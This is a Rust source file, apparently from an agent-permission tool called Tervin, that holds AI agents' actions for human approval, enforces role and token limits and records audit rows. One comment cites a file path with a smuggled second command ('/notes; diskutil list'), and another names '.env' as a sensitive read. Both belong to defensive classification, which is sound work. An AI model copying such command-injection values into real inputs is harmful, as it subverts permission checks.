fn shell_command<'a>(tool_name: &str, input: &'a serde_json::Value) -> Option<&'a str> {
    is_shell_tool(tool_name)
        .then(|| input.get("command").and_then(|v| v.as_str()))
        .flatten()
}

/// How a held request was answered.
///
/// Deliberately smaller than `ResolveResult`: what a blocked agent needs to be told is
/// whether to go ahead, and everything else about the answer — the scope, the grant, the
/// edited command — is the workspace's business and reaches the agent as the action
/// itself or not at all.
#[derive(Debug, Clone)]
pub enum HeldAnswer {
    Approved,
    Denied {
        reason: String,
    },
    /// The person approved it and a deny rule in force by then refused it (#918). `row` is the
    /// audit row that says so, once it is written, which is before a job queued after this.
    Refused {
        reason: String,
        row: Arc<std::sync::OnceLock<String>>,
    },
    /// What held it has changed, so it is decided afresh.
    AskAgain,
}

/// The agents currently blocked on a person, and how to wake each one.
///
/// **Why this exists at all.** Until it did, an action that needed a human was reported
/// to the runtime as a denial — literally `"Held for review… ask the agent to retry"` —
/// so the agent was refused and moved on while its request stayed in the pending set.
/// Every surface that listed those requests was offering rows that could be pressed and
/// changed nothing, which is Tervin claiming a gate it had already let go of.
///
/// **Why it is here and not in `rules-engine`.** That crate is synchronous and has no
/// async runtime; giving it one so it could wait would put a channel in the middle of
/// the pure policy layer. And the waking belongs where the answering already happens:
/// every answer, from the sheet, the banner, the menu bar extra and `tervin ctl`, goes
/// through `commands::resolve_request` and through nothing else. One registry beside
/// that one function is the whole mechanism.
///
/// A request with no waiter is the ordinary case, not an error: a command the user typed
/// and a trigger's held command are both held by a person who is already looking at the
/// window, and nothing is blocked on them.
pub struct Holds {
    waiting: Mutex<HashMap<RequestId, Waiter>>,
    /// What an approval sent to a waiter that reports delivery owes until that report (#687).
    /// `None` once Tervin is quitting: nothing reports in time then, so nothing is owed.
    owed: Mutex<Option<HashMap<RequestId, Owed>>>,
    /// Tells the window to read the pending set. Set once at startup, and never where there is no
    /// window.
    tell: std::sync::OnceLock<Box<dyn Fn() + Send + Sync>>,
    /// Threads held past a quit whose answers are being counted, or refused (#911).
    gates: Mutex<HashMap<ThreadId, AnswerGate>>,
}

/// Answers to one held Thread's requests on their way to its agent, and whether Tervin has begun
/// to let go of it, from when none may start.
#[derive(Default)]
struct AnswerGate {
    answering: usize,
    leaving: bool,
    /// What the record is owed of each request left waiting, if the agent is ended after all.
    left: Vec<Box<dyn FnOnce() + Send>>,
}

/// One answer on its way, counted until it is dropped.
pub struct Answering<'a> {
    holds: &'a Holds,
    thread: ThreadId,
}

impl Drop for Answering<'_> {
    fn drop(&mut self) {
        if let Some(gate) = self.holds.gates.lock().get_mut(&self.thread) {
            gate.answering -= 1;
        }
    }
}

/// An approval's grant, put in force once its agent is known to have heard it, and the row that
/// says it did not, written otherwise (#687, #688). The report is kept with them, so a quit reads
/// one already given.
struct Owed {
    grant: Option<rules_engine::policy::Granted>,
    unheard: AuditRecord,
    report: Option<DeliveryReceiver>,
}

/// Kept until its request is answered, the waiter gone or not, so an answer can say whether
/// it was heard (#500). `None` once the waiter has stopped waiting.
struct Waiter {
    tx: Option<tokio::sync::oneshot::Sender<HeldAnswer>>,
    /// When it stops waiting, if it does.
    until: Option<tokio::time::Instant>,
    /// The file edit it asks for, so the window can ask Proofmesh what it reaches (#342). Read
    /// by nothing that answers it, and gone with it.
    edit: Option<HeldEdit>,
    /// The host's id for the call that is held, so the person's answer is written against
    /// that call (#303).
    call: Option<String>,
    /// Whether its adapter says if an approval reached the agent.
    reports: bool,
}

/// An edit kept with its hold, and the Thread that asked for it.
pub type HeldEdit = (Arc<crate::impact::Edit>, Option<ThreadId>);

impl Default for Holds {
    fn default() -> Self {
        Self {
            waiting: Mutex::default(),
            owed: Mutex::new(Some(HashMap::new())),
            tell: std::sync::OnceLock::new(),
            gates: Mutex::default(),
        }
    }
}

impl Waiter {
    fn waiting(&self) -> bool {
        self.tx.as_ref().is_some_and(|tx| !tx.is_closed())
    }
}

impl Holds {
    /// Begin an answer to a request of `thread`, or `None` once Tervin is letting go of it: that
    /// answer would be sent by a window that is closing, or never.
    pub fn answering(&self, thread: &ThreadId) -> Option<Answering<'_>> {
        let mut gates = self.gates.lock();
        let gate = gates.entry(thread.clone()).or_default();
        if gate.leaving {
            return None;
        }
        gate.answering += 1;
        Some(Answering {
            holds: self,
            thread: thread.clone(),
        })
    }

    /// Take no more answers for `thread`, and wait for those that began to have been sent.
    pub async fn leave(&self, thread: &ThreadId) {
        self.gates.lock().entry(thread.clone()).or_default().leaving = true;
        while (self.gates.lock().get(thread)).is_some_and(|gate| gate.answering > 0) {
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
    }

    /// The agent of `thread` was not let go after all: say of what it had asked what is said of
    /// any agent that stopped waiting.
    pub fn not_left(&self, thread: &ThreadId) {
        let owed = match self.gates.lock().get_mut(thread) {
            Some(gate) => std::mem::take(&mut gate.left),
            None => return,
        };
        owed.into_iter().for_each(|say| say());
    }

    /// Whether Tervin has begun to let go of `thread`.
    pub fn is_leaving(&self, thread: &ThreadId) -> bool {
        self.gates
            .lock()
            .get(thread)
            .is_some_and(|gate| gate.leaving)
    }

    /// What tells the window that a request is held. The first one given is kept. It is called
    /// inside the decision, so it has to return at once.
    pub fn set_tell(&self, tell: impl Fn() + Send + Sync + 'static) {
        let _ = self.tell.set(Box::new(tell));
    }

    /// Register interest in `id` and hand back the end that will be woken.
    ///
    /// Called from the engine's `before_held`, so before anything can answer `id`.
    pub fn hold(
        &self,
        id: RequestId,
        until: Option<tokio::time::Instant>,
    ) -> tokio::sync::oneshot::Receiver<HeldAnswer> {
        let (tx, rx) = tokio::sync::oneshot::channel();
        // An entry stays after its agent has gone, which stopping a Thread mid-approval does
        // by dropping the future that waited: an answer given later has to be told it went
        // unheard. So there is one entry per held request nobody has answered, as the engine
        // holds one pending request each.
        //
        // shortcut: an entry whose request the engine stops holding unanswered (`withdraw`
        // with nothing to wake) stays for the life of the process; sweep against the pending
        // set if that ever grows.
        self.waiting.lock().insert(
            id,
            Waiter {
                tx: Some(tx),
                until,
                edit: None,
                call: None,
                reports: false,
            },
        );
        rx
    }

    /// Wake whatever is blocked on `id`, and say whether it heard: `false` only when
    /// something was held on `id` and is not told this answer.
    ///
    /// Not with an approval once its time is up, whether or not its own task has been run
    /// to notice: a busy worker can be late to look, and would take the answer for one
    /// that came in time. Decided and sent under the lock [`Self::stop_waiting`] takes, so
    /// the end of a hold and an answer are one moment and one of them wins (#498).
    pub fn release(&self, id: &RequestId, answer: HeldAnswer) -> bool {
        let mut waiting = self.waiting.lock();
        let Some(waiter) = waiting.remove(id) else {
            return true;
        };
        let late = waiter
            .until
            .is_some_and(|until| tokio::time::Instant::now() >= until);
        match waiter.tx {
            Some(tx)
                if !late
                    || matches!(
                        answer,
                        HeldAnswer::Denied { .. } | HeldAnswer::Refused { .. }
                    ) =>
            {
                tx.send(answer).is_ok()
            }
            _ => false,
        }
    }

    /// Whether an agent is still blocked on `id`, and not past the end of its hold, which a
    /// busy worker can be late to notice.
    pub fn is_waiting(&self, id: &RequestId) -> bool {
        let waiting = self.waiting.lock();
        waiting.get(id).is_some_and(|waiter| {
            waiter.waiting()
                && waiter
                    .until
                    .is_none_or(|until| tokio::time::Instant::now() < until)
        })
    }

    /// Stop waiting on `id` at the end of its hold, unless an answer was sent first: then
    /// `false`, and the answer is in the receiver.
    pub fn stop_waiting(&self, id: &RequestId) -> bool {
        match self.waiting.lock().get_mut(id) {
            // What it asked for goes with the wait; an answer given later needs none of it.
            Some(waiter) => {
                waiter.edit = None;
                // An answer given now reaches no call, so it is written against none (#303).
                waiter.call = None;
                waiter.tx.take().is_some()
            }
            None => false,
        }
    }

    /// Keep the edit `id` asks for beside its waiter, for as long as it waits.
    pub fn note_edit(&self, id: &RequestId, edit: HeldEdit) {
        if let Some(waiter) = self.waiting.lock().get_mut(id) {
            waiter.edit = Some(edit);
        }
    }

    /// Keep the host's call id beside `id`'s waiter, for whoever answers it.
    pub fn note_call(&self, id: &RequestId, call: &str) {
        if let Some(waiter) = self.waiting.lock().get_mut(id) {
            waiter.call = Some(call.to_string());
        }
    }

    /// Note that `id`'s adapter says whether an approval reached its agent.
    pub fn note_reports(&self, id: &RequestId) {
        if let Some(waiter) = self.waiting.lock().get_mut(id) {
            waiter.reports = true;
        }
    }

    /// Whether an approval of `id` is to wait for its adapter's report before it grants anything.
    pub fn reports(&self, id: &RequestId) -> bool {
        self.waiting
            .lock()
            .get(id)
            .is_some_and(|waiter| waiter.reports)
    }

    /// Keep what an approval of `id` owes until its report settles it, or hand back its row when
    /// Tervin is quitting.
    pub fn owe(
        &self,
        id: RequestId,
        grant: Option<rules_engine::policy::Granted>,
        unheard: AuditRecord,
    ) -> Result<(), Box<AuditRecord>> {
        match self.owed.lock().as_mut() {
            Some(owed) => {
                let report = None;
                owed.insert(
                    id,
                    Owed {
                        grant,
                        unheard,
                        report,
                    },
                );
                Ok(())
            }
            None => Err(Box::new(unheard)),
        }
    }

    /// Take back what an approval of `id` owes, as one that reached nobody: `false` if a quit
    /// has written its row already.
    pub fn disown(&self, id: &RequestId) -> bool {
        self.owed
            .lock()
            .as_mut()
            .is_some_and(|owed| owed.remove(id).is_some())
    }

    /// Keep the adapter's report on `id`'s approval with what it settles, before the agent is
    /// answered and so before it can report: a quit reads a report already given (#688). `false`
    /// if nothing is owed.
    fn await_report(&self, id: &RequestId, delivered: DeliveryReceiver) -> bool {
        match self.owed.lock().as_mut().and_then(|owed| owed.get_mut(id)) {
            Some(owed) => {
                owed.report = Some(delivered);
                true
            }
            None => false,
        }
    }

    /// Settle `id`'s approval on its report: its grant in force if the agent heard it, its row
    /// written if not.
    async fn settle_on_report(&self, id: &RequestId, rules: &RulesEngine, recorder: &Recorder) {
        let grant = std::future::poll_fn(|cx| {
            let mut owed = self.owed.lock();
            let Some(map) = owed.as_mut() else {
                return std::task::Poll::Ready(None);
            };
            let Some(report) = map.get_mut(id).and_then(|o| o.report.as_mut()) else {
                return std::task::Poll::Ready(None);
            };
            let heard =
                std::task::ready!(std::future::Future::poll(std::pin::Pin::new(report), cx));
            let Some(Owed { grant, unheard, .. }) = map.remove(id) else {
                return std::task::Poll::Ready(None);
            };
            if heard == Ok(Delivery::PassedOn) {
                return std::task::Poll::Ready(grant);
            }
            // Under the lock a quit drains by, so it finds this owed or its row queued.
            recorder.queue(move |rows| rows.audit(unheard));
            std::task::Poll::Ready(None)
        })
        .await;
        if let Some(grant) = grant {
            rules.put_in_force(grant);
        }
    }

    /// Settle `id`'s approval as not heard, for a wait dropped with it unread.
    fn unheard(&self, id: &RequestId, recorder: &Recorder) {
        let mut owed = self.owed.lock();
        if let Some(Owed { unheard, .. }) = owed.as_mut().and_then(|owed| owed.remove(id)) {
            recorder.queue(move |rows| rows.audit(unheard));
        }
    }

    /// At quit: write each approval still owed as not heard, unless its report already said it
    /// was, and owe nothing more (#688).
    pub fn close(&self, recorder: &Recorder) {
        let mut owed = self.owed.lock();
        for (_, mut owed) in owed.take().into_iter().flatten() {
            let heard = owed.report.as_mut().map(|report| report.try_recv());
            if heard != Some(Ok(Delivery::PassedOn)) {
                let unheard = owed.unheard;
                recorder.queue(move |rows| rows.audit(unheard));
            }
        }
    }

    /// The host's call id a held request is about, while it is held.
    pub fn call(&self, id: &RequestId) -> Option<String> {
        self.waiting.lock().get(id)?.call.clone()
    }

    /// The edit a request that is still held asks for, if it asks for one.
    pub fn edit(&self, id: &RequestId) -> Option<HeldEdit> {
        self.waiting.lock().get(id)?.edit.clone()
    }

    /// Forget `id` without answering it, for a request answered somewhere that wakes nothing.
    pub fn abandon(&self, id: &RequestId) {
        self.waiting.lock().remove(id);
    }

    /// How many requests are registered here, answered or not: what a leak would grow.
    pub fn entries(&self) -> usize {
        self.waiting.lock().len()
    }

    /// How many agents are blocked on a person right now.
    ///
    /// Not the same number as `RulesEngine::pending_count`, and the difference is worth
    /// having: pending counts requests waiting for an answer, and this counts the ones
    /// where something is actually stopped until it arrives.
    pub fn blocked(&self) -> usize {
        self.waiting.lock().values().filter(|w| w.waiting()).count()
    }
}

/// Whether an agent's request still wants its banner when the banner's queued job runs: one
/// answered from the sheet meanwhile is no longer the engine's, though its agent is woken only
/// by the answer's own job behind this one, and its banner would answer nothing (#501).
pub(crate) fn banner_due(rules: &RulesEngine, holds: &Holds, id: &RequestId) -> bool {
    holds.is_waiting(id)
        && rules
            .pending_requests()
            .iter()
            .any(|request| &request.id == id)
}

/// Take back an answered request's banner from the recorder's queue, where its banner job runs:
/// one queued before the answer took the request has posted by then, and one queued after finds
/// it answered and posts nothing (#501).
pub(crate) fn withdraw_banner(recorder: &Recorder, id: &RequestId, take_back: fn(&str)) {
    let id = id.as_str().to_string();
    recorder.queue(move |_| take_back(&id));
}

/// What each Thread launched for a Task is held to beyond the rules.
///
/// In memory only, because a Thread's session does not outlive the application either; and
/// nothing removes an entry, so a request arriving as its Thread ends is still held.
///
/// shortcut: a limit set from another running Tervin is not seen until a restart; reread
/// the board if two are ever open on one.
#[derive(Default)]
struct LaunchTerms {
    threads: HashMap<ThreadId, Launched>,
    /// Each of those Tasks' tokens, the running count of which is here.
    tasks: HashMap<tervin_core::TaskId, tervin_work::TokenUse>,
    /// Tokens of theirs the board would not take, for the next look to try again.
    unkept: HashMap<tervin_core::TaskId, u64>,
}

/// The Role a Thread was launched under, as the person previewed it: what the arbiter holds
/// its calls to before Tervin Rules (spec 012 US3).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RoleHold {
    pub id: String,
    pub name: String,
    pub tools: std::collections::BTreeSet<tervin_core::ToolKind>,
}

impl RoleHold {
    /// Why this Role refuses a call `runtime_id` names `tool_name`, or `None` where it holds
    /// the call's kind. A Role holding all six checks nothing; under a narrower one a call
    /// Tervin cannot classify is refused rather than guessed at (plan.md D3).
    fn refuses(&self, runtime_id: &str, tool_name: &str) -> Option<RoleRefusal> {
        if self.tools.len() == tervin_core::ToolKind::ALL.len() {
            return None;
        }
        let held = self
            .tools
            .iter()
            .map(|kind| kind.word())
            .collect::<Vec<_>>()
            .join(", ");
        let held = if held.is_empty() { "none".into() } else { held };
        let (reason, detail) = match agent_runtime::runtime::tool_kind(runtime_id, tool_name) {
            Some(kind) if self.tools.contains(&kind) => return None,
            Some(kind) => (
                format!(
                    "Outside the {} role's tools ({}). Its tools are {held}.",
                    self.name,
                    kind.word()
                ),
                format!(
                    "Outside the {} role's tools (role {}): {}.",
                    self.name,
                    self.id,
                    kind.word()
                ),
            ),
            None => {
                let reason = format!(
                    "Tervin cannot classify `{tool_name}` under the {} role's tools ({held}), so \
                     it is refused.",
                    self.name
                );
                let detail = format!("{reason} (role {})", self.id);
                (reason, detail)
            }
        };
        Some(RoleRefusal {
            role: self.name.clone(),
            reason,
            detail,
        })
    }
}

/// A Role's refusal: what the agent is told, and what the audit row says.
struct RoleRefusal {
    role: String,
    reason: String,
    detail: String,
}

/// The audit `actor` of a refusal a Role's tools made, beside `tervin` for Rules'.
const ROLE_TOOLS: &str = "role-tools";

#[derive(Default)]
struct Launched {
    /// Its Role's level, fixed at launch (#100).
    level: tervin_core::PermissionLevel,
    /// Its Role's tools, fixed at launch; `None` for no Role, which is not checked.
    role: Option<RoleHold>,
    /// The Task whose token limit it shares (#111).
    task: Option<tervin_core::TaskId>,
    /// How many of its session's tokens the Task already has.
    counted: u64,
}

/// Runs its closure when dropped, unless it was taken out first.
pub(crate) struct OnDrop<F: FnOnce()>(pub(crate) Option<F>);

impl<F: FnOnce()> Drop for OnDrop<F> {
    fn drop(&mut self) {
        if let Some(f) = self.0.take() {
            f();
        }
    }
}

type HeldReceiver = tokio::sync::oneshot::Receiver<HeldAnswer>;
type DeliveryReceiver = tokio::sync::oneshot::Receiver<Delivery>;

/// A held request's waiter: its two receivers, handed to `gone` if it is dropped while armed.
struct Waiting<F: FnOnce(Option<HeldReceiver>, Option<DeliveryReceiver>)> {
    woken: Option<HeldReceiver>,
    delivered: Option<DeliveryReceiver>,
    gone: Option<F>,
}

impl<F: FnOnce(Option<HeldReceiver>, Option<DeliveryReceiver>)> Drop for Waiting<F> {
    fn drop(&mut self) {
        if let Some(gone) = self.gone.take() {
            gone(self.woken.take(), self.delivered.take());
        }
    }
}

/// The workspace that drew the form may no longer be in front when Stop withdraws it.
type DismissForm = Box<dyn FnOnce() + Send>;
type ShowForm = Box<dyn Fn(&FormRequest) -> Option<DismissForm> + Send + Sync>;

#[derive(Default)]
pub(crate) struct ThreadForms {
    show: std::sync::OnceLock<ShowForm>,
    waiting: Mutex<HashMap<String, PendingForm>>,
}

struct PendingForm {
    thread_id: ThreadId,
    fields: Vec<FormField>,
    until: tokio::time::Instant,
    answer: tokio::sync::oneshot::Sender<FormReply>,
}

/// Stop drops the asking future. Clean up then too, even if nobody presses a button.
struct OpenForm<'a> {
    forms: &'a ThreadForms,
    id: &'a str,
    dismiss: Option<DismissForm>,
}

impl Drop for OpenForm<'_> {
    fn drop(&mut self) {
        let pending = self.forms.waiting.lock().remove(self.id);
        if pending.is_some() {
            if let Some(dismiss) = self.dismiss.take() {
                dismiss();
            }
        }
    }
}

impl ThreadForms {
    /// Whether a form of this Thread's is open for the person.
    fn asked_by(&self, thread: &ThreadId) -> bool {
        let waiting = self.waiting.lock();
        waiting.values().any(|form| &form.thread_id == thread)
    }

    pub(crate) fn show_with(&self, show: ShowForm) {
        let _ = self.show.set(show);
    }

    pub(crate) fn answer(&self, id: &str, answer: FormReply) -> Result<(), String> {
        let closed = "This form is no longer waiting for an answer.";
        let mut waiting = self.waiting.lock();
        let std::collections::hash_map::Entry::Occupied(entry) = waiting.entry(id.to_owned())
        else {
            return Err(closed.into());
        };
        // A bad answer leaves the sheet open for a correction. The deadline still
        // applies if the worker that will wake on the timer has not run yet.
        answer.check(&entry.get().fields)?;
        if tokio::time::Instant::now() >= entry.get().until {
            return Err(closed.into());
        }
        entry
            .remove()
            .answer
            .send(answer)
            .map_err(|_| closed.into())
    }

    async fn ask_until(&self, request: FormRequest, until: tokio::time::Instant) -> FormReply {
        let Some(show) = self.show.get() else {
            return FormReply::Declined;
        };
        // Register before emitting so even an immediate answer has a receiver.
        let (answer, received) = tokio::sync::oneshot::channel();
        self.waiting.lock().insert(
            request.form_id.clone(),
            PendingForm {
                thread_id: request.thread_id.clone(),
                fields: request.fields.clone(),
                until,
                answer,
            },
        );
        let open = OpenForm {
            forms: self,
            id: &request.form_id,
            dismiss: show(&request),
        };
        if open.dismiss.is_none() {
            return FormReply::Declined;
        }
        match tokio::time::timeout_at(until, received).await {
            Ok(Ok(reply)) => reply,
            _ => FormReply::Cancelled,
        }
    }
}

#[async_trait::async_trait]
impl FormAsker for ThreadForms {
    async fn ask(&self, request: FormRequest) -> FormReply {
        // A lost window must not leave the host waiting for the life of the Thread.
        let until = tokio::time::Instant::now() + Duration::from_secs(10 * 60);
        self.ask_until(request, until).await
    }
}

/// Tervin Rules acting as an agent runtime's permission arbiter.
///
/// Reached only when a runtime asks Tervin before acting. Every decision is
/// written to the audit log, whichever way it goes, so the record shows what was
/// requested as well as what ran.
struct TervinArbiter {
    rules: Arc<RulesEngine>,
    recorder: Arc<Recorder>,
    /// Shared with the application, because the thing that wakes a hold is
    /// `commands::resolve_request` and that runs nowhere near here.
    holds: Arc<Holds>,
    /// What each Thread's Role holds it to, looked up here rather than carried by each
    /// request, so an adapter cannot leave it out.
    terms: Arc<RwLock<LaunchTerms>>,
    /// Whether the Thread's Task has used all its tokens, asked for at the moment of the
    /// decision and, like `ground`, through a closure.
    limit: LimitReader,
    /// Ends a Thread's turn.
    pause: Arc<dyn Fn(&ThreadId) + Send + Sync>,
    /// Where the action is standing, asked for at the moment of the decision.
    ///
    /// A closure rather than a reference to [`AppState`], for the reason
    /// [`crate::ctl::CtlDeps`] is built the same way: the arbiter is the thing under
    /// test in `state.rs`'s own module, and a test that had to build a whole application
    /// state — a database, a registry, a file index, a git service — to ask one question
    /// about a command line would be a test nobody writes. It also breaks what would
    /// otherwise be a reference cycle: `AppState` holds the arbiter.
    ///
    /// Asked at decision time and never cached: a pane changes directory and a worktree
    /// is removed, and a ground read at startup would place paths against somewhere the
    /// action was never aimed.
    ground: GroundReader,
    /// publish-guard, looked for when an action publishes or commits (spec 026 FR-002), through
    /// a closure for `ground`'s reason: a test hands it a stand-in.
    publish_guard: Arc<dyn Fn() -> Option<crate::publish_guard::Guard> + Send + Sync>,
    /// circuit-breaker's `cb`, looked for when a session is open where the Thread stands (spec
    /// 022 FR-001), or why it cannot be asked.
    breaker: Arc<dyn Fn() -> Result<crate::circuit_breaker::Breaker, String> + Send + Sync>,
    /// The directory a Thread was started in, whose session holds it wherever it has `cd`ed to.
    started_in: StartedIn,
    /// The folder each Claude Code Thread's process keeps its own files in, as its adapter said.
    /// Never removed as a Thread ends, as [`LaunchTerms`] is not: one path each, in memory only.
    notes: RwLock<HashMap<ThreadId, String>>,
}

/// Where an action is standing, asked for at the moment of the decision.
///
/// A name rather than the type written out, because the type is four lines and appears in
/// a struct field, a constructor and every test fixture that builds one — and because a
/// reader meeting `Arc<dyn Fn(Option<&ThreadId>, &str) -> …>` in a field list learns
/// nothing from it that this name does not say.
type GroundReader = Arc<dyn Fn(Option<&ThreadId>, &str) -> rules_engine::Ground + Send + Sync>;

/// The directory a Thread was started in, where this window knows it.
type StartedIn = Arc<dyn Fn(&ThreadId) -> Option<PathBuf> + Send + Sync>;

/// Why a Thread's next action waits for a person, where a token limit says so.
type LimitReader = Arc<dyn Fn(&ThreadId) -> Option<rules_engine::LimitReached> + Send + Sync>;

/// Put a refusal in the ledger, and say so in the log if it could not go in.
///
/// Swallowed rather than propagated, because the agent has already been refused: a
/// database that will not accept a row must not also stop the gate from refusing the
/// action. Logged at `warn` rather than `debug` for the reason the Block recorder is — a
/// ledger that quietly stopped recording is the one failure this feature cannot tolerate.
///
/// `audit` is the id of the row that says who refused and why, where one was written.
#[allow(
    clippy::too_many_arguments,
    reason = "`ledger::record_refusal`'s, and whether the text is a command"
)]
fn record_refusal(
    rows: &crate::recorder::Rows,
    audit: Option<&str>,
    thread_id: &ThreadId,
    runtime_id: &str,
    action: &str,
    ground: &rules_engine::Ground,
    gate: Gate,
    command_text: bool,
) {
    if let Err(e) = crate::ledger::record_refusal(
        &rows.store,
        crate::ledger::refused_id(audit),
        thread_id,
        runtime_id,
        action,
        &ground.cwd,
        ground,
        gate,
    ) {
        tracing::warn!("a refusal could not be recorded in the ledger: {e}");
        rows.not_stored(thread_id);
    }
    // After the row, so a refusal that reaches no channel is still in the Ledger.
    if let Some(event) = crate::connect::gate_event(&gate) {
        crate::connect::notify(
            event,
            &crate::past_notices::Source {
                thread: Some(thread_id.clone()),
                dir: Some(ground.cwd.clone()),
                ..Default::default()
            },
            crate::connect::Context {
                thread_id: Some(thread_id.as_str().to_string()),
                // A tool's input is not command text, whatever the switch says.
                command: command_text.then(|| action.to_string()),
                ..Default::default()
            },
        );
    }
}

#[async_trait::async_trait]
impl PermissionArbiter for TervinArbiter {
    fn keeps_notes_in(&self, thread_id: &ThreadId, folder: Option<PathBuf>) {
        let mut folders = self.notes.write();
        match folder {
            Some(folder) => folders.insert(thread_id.clone(), folder.display().to_string()),
            None => folders.remove(thread_id),
        };
    }

    async fn decide(&self, request: ArbiterRequest<'_>) -> ArbiterDecision {
        self.decide_with(request, None, None).await
    }

    async fn decide_reporting(
        &self,
        request: ArbiterRequest<'_>,
        delivered: tokio::sync::oneshot::Receiver<Delivery>,
    ) -> ArbiterDecision {
        self.decide_with(request, Some(delivered), None).await
    }

    async fn decide_unconfirmed(
        &self,
        request: ArbiterRequest<'_>,
        asked: &Unconfirmed<'_>,
        delivered: tokio::sync::oneshot::Receiver<Delivery>,
    ) -> ArbiterDecision {
        self.decide_with(request, Some(delivered), Some(asked))
            .await
    }
}

/// What the audit log says of a request that was open when Tervin let go of a held agent (#911).
pub const LEFT_WAITING: &str = "left_waiting";
const LEFT_WAITING_DETAIL: &str = "Tervin closed before anyone answered, so nothing was decided. \
     The agent was left waiting.";

const DELIVERED_REFUSAL: &str = "This refusal was passed on to the agent's runtime, which does \
     not report what it did with it, so the Ledger does not record that it stopped anything.";

/// What the audit log says of a refusal its adapter did not report passing on (#236).
const UNDELIVERED_REFUSAL: &str = "The agent may not have heard this refusal: it was not \
     reported passed on before the agent stopped waiting, so the Ledger does not record that it \
     stopped anything.";

impl TervinArbiter {
    /// Where a Claude Code Thread writes without being asked, though it is outside the project
    /// (#521): its plans, and the memory of the project it was started for and of no other.
    /// `specs/writes-claude-notes-521/plan.md` says what stays asked about.
    fn claude_notes(
        &self,
        thread_id: &ThreadId,
        ground: &rules_engine::Ground,
    ) -> Vec<(String, String)> {
        let Some(folder) = self.notes.read().get(thread_id).cloned() else {
            return Vec::new();
        };
        // Claude Code keeps one memory for a repository and all its worktrees. Without a worktree,
        // only a Thread started in the open project's own folder: from one inside it or above it,
        // the window's project may not be the Thread's.
        let project = ground.repository.clone().or_else(|| {
            let open = ground.project_root.clone()?;
            let started = (self.started_in)(thread_id)?;
            (started == Path::new(&open)).then_some(open)
        });
        let memory = project
            .and_then(|project| agent_runtime::claude::project_folder(&project))
            .map(|name| format!("projects/{name}/memory"));
        [Some("plans".to_string()), memory]
            .into_iter()
            .flatten()
            .map(|under| (folder.clone(), under))
            .collect()
    }

    /// circuit-breaker's refusal of a call put to it as `asks`, or Tervin's where a session is
    /// open and could not be asked. `left` is what remains of the caller's hold.
    async fn ask_breaker(
        &self,
        thread_id: &ThreadId,
        cwd: &str,
        asks: Vec<Vec<String>>,
        left: Option<Duration>,
    ) -> Option<crate::publish_guard::Refusal> {
        use crate::circuit_breaker::{consult, Answer, CHECK_BOUND, NAME};
        let mut dirs = vec![PathBuf::from(cwd)];
        dirs.extend((self.started_in)(thread_id));
        // One bound over all of it, the look for a session too: a share that stopped answering
        // must not hold the call past its hook.
        let most = left.map_or(CHECK_BOUND, |left| left.min(CHECK_BOUND));
        let find = Arc::clone(&self.breaker);
        let asked = tokio::task::spawn_blocking(move || consult(&dirs, &asks, most, &|| find()));
        let answer = match tokio::time::timeout(most, asked).await {
            Ok(Ok(answer)) => answer?,
            _ => Answer::Failed(format!(
                "Tervin could not learn within {} ms whether a session holds this call, so it is \
                 refused. A person can close a session with `cb end`.",
                most.as_millis()
            )),
        };
        let (why, authority) = match answer {
            Answer::Permitted => return None,
            Answer::Refused(why) => (why, NAME),
            Answer::Failed(why) => (why, "tervin"),
        };
        Some(crate::publish_guard::Refusal {
            reason: format!("{NAME}: {why}"),
            authority: authority.to_string(),
        })
    }

    async fn decide_with(
        &self,
        request: ArbiterRequest<'_>,
        delivered: Option<tokio::sync::oneshot::Receiver<Delivery>>,
        unconfirmed: Option<&Unconfirmed<'_>>,
    ) -> ArbiterDecision {
        let ArbiterRequest {
            thread_id,
            runtime_id,
            tool_name,
            input,
            files,
            cwd,
            wait,
            answering,
            call_id,
        } = request;
        // The hold's budget runs from here, so what delays it below comes out of it rather than
        // pushing its end past the caller's own deadline (#499).
        let (asked, asked_at) = (tokio::time::Instant::now(), tervin_core::now());

        // Render the action the way the user will see it — and, more importantly,
        // the way the classifier has to read it. Everything below hangs off this
        // string: `RulesEngine::evaluate` hands it to `classify`, matches policy
        // patterns against it, and keys standing grants on it.
        let command = shell_command(tool_name, input);
        let action = match (command, unconfirmed) {
            (Some(command), _) => command.to_string(),
            (None, Some(said)) => said.words.to_string(),
            (None, None) => format!(
                "{tool_name} {}",
                agent_runtime::claude::normalize::summarise_tool_input(tool_name, input, cwd)
            ),
        };

        let mut ground = (self.ground)(Some(thread_id), cwd);
        if runtime_id == agent_runtime::claude::RUNTIME_ID {
            ground.notes = self.claude_notes(thread_id, &ground);
        }
        // Muse's subjects are rated from their kind, and so is a file Claude Code reads: its
        // path is a name, and read as a command line `/notes; diskutil list` was Critical
        // (#521).
        let mut subject = match runtime_id {
            // Typed by the adapter, and rated by whichever of them rates highest here: the ground
            // is this arbiter's, not the adapter's. `None` leaves it to the command line.
            _ if unconfirmed.is_some() => unconfirmed.and_then(|said| {
                let (_, at) = rules_engine::rate_request(command, &said.subjects, &ground);
                at.map(|at| said.subjects[at])
            }),
            agent_runtime::muse::RUNTIME_ID => {
                agent_runtime::muse::protocol::rated_subject(tool_name, input)
            }
            agent_runtime::claude::RUNTIME_ID if matches!(tool_name, "Read" | "NotebookRead") => {
                Some(Subject::File {
                    kind: tool_name,
                    access: Some("read"),
                    path: named_file(input),
                })
            }
            // A search reads its directory, the cwd without one, and the files its pattern names:
            // rated from whichever rates highest, the directory on a tie (#521). Grep's pattern
            // is read as a name too, so `.env` in it still asks as its rendering did.
            agent_runtime::claude::RUNTIME_ID if matches!(tool_name, "Grep" | "Glob" | "LS") => {
                let field = |key| input.get(key).and_then(serde_json::Value::as_str);
                let (pattern, glob) = match tool_name {
                    "Glob" => (field("pattern"), None),
                    "Grep" => (field("pattern"), field("glob")),
                    _ => (None, None),
                };
                [pattern, glob, Some(field("path").unwrap_or("."))]
                    .into_iter()
                    .flatten()
                    .map(|path| Subject::File {
                        kind: tool_name,
                        access: Some("read"),
                        path: Some(path),
                    })
                    .max_by_key(|subject| rules_engine::classify_subject(subject, &ground).level)
            }
            // Rated as a write to a file it does not name, rather than from its rendering (#608).
            agent_runtime::claude::RUNTIME_ID
                if CLAUDE_FILE_WRITES.contains(&tool_name) && named_file(input).is_none() =>
            {
                Some(Subject::File {
                    kind: tool_name,
                    access: Some("write"),
                    path: None,
                })
            }
            _ => None,
        };
        if subject.is_none() && command.is_none() && !files.is_empty() {
            // Asked once for all of them, so a disk that does not answer costs one wait (#521).
            let leaves = (files.len() > 1)
                .then(|| rules_engine::file_leaves(files, &ground, true))
                .flatten()
                .map(|(at, _)| files[at].as_str());
